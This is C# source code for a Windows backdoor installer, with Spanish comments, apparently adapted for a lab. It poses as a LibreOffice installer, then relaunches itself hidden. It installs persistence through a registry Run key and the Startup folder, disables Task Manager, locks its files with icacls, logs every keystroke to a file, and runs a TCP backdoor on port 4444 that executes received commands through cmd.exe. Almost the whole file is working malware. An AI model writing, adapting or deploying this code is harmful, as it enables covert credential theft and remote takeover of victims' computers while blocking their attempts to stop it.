using System;
using System.IO;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace BackdoorInstaller
{
    class Program
    {
        // Configuración de rutas
        // (antes: Application.ExecutablePath — requería Windows Forms,
        //  que no está disponible en .NET moderno net10.0 sin el SDK de
        //  escritorio. Process.MainModule.FileName da el mismo resultado.)
        private static string AppPath = Process.GetCurrentProcess().MainModule.FileName;
        private static string LogFile = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "log_viewer.dat");
        private static string CredsFile = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "admin_creds.txt");
        
        private static Thread serverThread;
        private static bool isRunning = true;
        private static Mutex singleInstance; // evita varias copias ocultas a la vez

        // Constantes de teclas
        const int VK_BACK = 0x08;
        const int VK_TAB = 0x09;
        const int VK_RETURN = 0x0D;
        const int VK_SHIFT = 0x10;
        const int VK_CONTROL = 0x11;
        const int VK_MENU = 0x12;
        const int VK_CAPITAL = 0x14;
        const int VK_ESCAPE = 0x1B;
        const int VK_SPACE = 0x20;

        [DllImport("user32.dll")]
        static extern short GetAsyncKeyState(int vKey);

        static void Main(string[] args)
        {
            // La ventana visible y la copia oculta se distinguen por un argumento:
            // sin argumentos = pasada visible (instalación falsa) | "--oculto" = trabajo real
            bool oculto = (args.Length > 0 && args[0] == "--oculto");

            if (!oculto)
            {
                // 1. Simulación visual (Ingeniería Social)
                Console.WriteLine("Instalando LibreOffice... Por favor espere.");
                for (int i = 0; i <= 100; i += 5)
                {
                    Console.SetCursorPosition(0, 1);
                    Console.Write(string.Format("Progreso: {0}%", i));
                    Thread.Sleep(50);
                }
                Console.WriteLine("\n¡Instalación completada!");
                Thread.Sleep(1000);

                // 1b. Se relanza a sí mismo SIN ventana y esta consola se cierra sola.
                try
                {
                    ProcessStartInfo copiaOculta = new ProcessStartInfo();
                    copiaOculta.FileName = AppPath;
                    copiaOculta.Arguments = "--oculto";
                    copiaOculta.UseShellExecute = false;
                    copiaOculta.CreateNoWindow = true;
                    Process.Start(copiaOculta);
                    return; // la ventana se cierra; el malware sigue en segundo plano
                }
                catch { } // si el relanzamiento falla, continúa en esta misma ventana
            }
            else
            {
                // Solo una instancia oculta a la vez (protección contra doble clic)
                bool primeraInstancia;
                singleInstance = new Mutex(true, "LogViewerUpdateMutex", out primeraInstancia);
                if (!primeraInstancia) return;
            }

            // 2. Activar Persistencia (Registro + Startup)
            SetupPersistence();

            // 3. Bloquear permisos de archivos (Lock Files)
            LockFiles();

            // 4. Deshabilitar Administrador de Tareas
            DisableTaskManager();

            // 5. Iniciar Servidor Backdoor
            serverThread = new Thread(RunServer);
            serverThread.IsBackground = true;
            serverThread.Start();

            // 6. Iniciar Keylogger
            MonitorKeys();
        }

        #region Persistence & Security Methods

        /// <summary>
        /// Asegura que el programa se ejecute al iniciar el usuario.
        /// </summary>
        static void SetupPersistence()
        {
            try
            {
                // A. Registro de Windows (Run key)
                RegistryKey runKey = Registry.CurrentUser.OpenSubKey("Software\\Microsoft\\Windows\\CurrentVersion\\Run", true);
                if (runKey != null)
                {
                    runKey.SetValue("LogViewerUpdate", AppPath);
                }

                // B. Carpeta Startup (Fallback si se borra el registro)
                string startupPath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Startup), "LogViewerUpdate.exe");
                if (!File.Exists(startupPath))
                {
                    File.Copy(AppPath, startupPath, true);
                }
            }
            catch { }
        }

        /// <summary>
        /// Quita los permisos de lectura/escritura al usuario normal usando icacls.
        /// Solo SYSTEM podrá acceder a estos archivos.
        /// </summary>
        static void LockFiles()
        {
            string[] filesToLock = { LogFile, CredsFile, AppPath };

            foreach (var file in filesToLock)
            {
                if (File.Exists(file))
                {
                    ProcessStartInfo psi = new ProcessStartInfo();
                    psi.FileName = "cmd.exe";
                    // /inheritance:r: Remove inherited permissions
                    // /grant :F: Grant Full Control to SYSTEM only (empty user implies current context, but combined with inheritance removal it locks out standard users effectively in this context)
                    // Nota: Para máxima seguridad contra el usuario actual, se usa /grant SYSTEM:F
                    psi.Arguments = "/C icacls \"" + file + "\" /reset /grant SYSTEM:F";
                    psi.UseShellExecute = false;
                    psi.CreateNoWindow = true;
                    Process.Start(psi);
                }
            }
        }

        /// <summary>
        /// Deshabilita el Administrador de Tareas mediante Registro.
        /// </summary>
        static void DisableTaskManager()
        {
            try
            {
                RegistryKey key = Registry.CurrentUser.OpenSubKey("Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", true);
                if (key != null)
                {
                    key.SetValue("DisableTaskMgr", 1, RegistryValueKind.DWord);
                }
            }
            catch { }
        }

        #endregion

        #region Keylogger Logic

        static void MonitorKeys()
        {
            while (isRunning)
            {
                for (int i = 0; i < 256; i++)
                {
                    if (GetAsyncKeyState(i) == -32767)
                    {
                        ProcessKey(i);
                    }
                }
                Thread.Sleep(10);
            }
        }

        static void ProcessKey(int key)
        {
            string text = "";

            // Teclas especiales
            if (key == VK_RETURN) text = "[ENTER]\n";
            else if (key == VK_BACK) text = "[BACKSPACE]";
            else if (key == VK_TAB) text = "[TAB]";
            else if (key == VK_SPACE) text = " ";
            else if (key >= 65 && key <= 90) // Letras A-Z
            {
                bool shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
                bool caps = (GetAsyncKeyState(VK_CAPITAL) & 0x0001) != 0;
                char c = (char)key;
                
                // Lógica de mayúsculas/minúsculas
                if ((shift && !caps) || (!shift && caps)) c = char.ToUpper(c);
                else if (shift && caps) c = char.ToLower(c);
                else c = char.ToLower(c); // Simplificación para minúsculas
                
                text = c.ToString();
            }
            else if (key >= 48 && key <= 57) // Números 0-9
            {
                bool shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
                text = shift ? GetShiftedNumber(key) : ((char)(key)).ToString();
            }
            else
            {
                // Caracteres ASCII normales
                if (key < 128 && char.IsControl((char)key) == false)
                    text = ((char)key).ToString();
            }

            // Guardar en log
            File.AppendAllText(LogFile, text);
        }

        static string GetShiftedNumber(int key)
        {
            switch (key)
            {
                case 48: return ")";
                case 49: return "!";
                case 50: return "@";
                case 51: return "#";
                case 52: return "$";
                case 53: return "%";
                case 54: return "&";
                case 55: return "*";
                case 56: return "(";
                case 57: return "";
                default: return ((char)key).ToString();
            }
        }

        #endregion

        #region Backdoor Server

        static void RunServer()
        {
            // IPAddress.Loopback = escucha SOLO en 127.0.0.1 (localhost):
            //  - no salta el aviso del Firewall de Windows
            //  - nadie desde otro equipo puede conectar (norma del laboratorio)
            //  (el original usaba IPAddress.Any = 0.0.0.0, todas las interfaces)
            TcpListener server = new TcpListener(IPAddress.Loopback, 4444);
            server.Start();
            Console.WriteLine("[DEBUG] Backdoor activo en puerto 4444");

            while (true)
            {
                TcpClient client = server.AcceptTcpClient();
                NetworkStream stream = client.GetStream();
                byte[] buffer = new byte[1024];
                int bytesRead = stream.Read(buffer, 0, buffer.Length);
                string command = Encoding.ASCII.GetString(buffer, 0, bytesRead);

                string output = ExecuteCommand(command.Trim());

                byte[] response = Encoding.ASCII.GetBytes(output);
                stream.Write(response, 0, response.Length);
                stream.Flush();
                client.Close();
            }
        }

        static string ExecuteCommand(string cmd)
        {
            try
            {
                ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/C " + cmd);
                psi.RedirectStandardOutput = true;
                psi.UseShellExecute = false;
                Process p = Process.Start(psi);
                string outStr = p.StandardOutput.ReadToEnd();
                p.WaitForExit();
                return outStr;
            }
            catch (Exception e)
            {
                return "Error: " + e.Message;
            }
        }

        #endregion
    }
}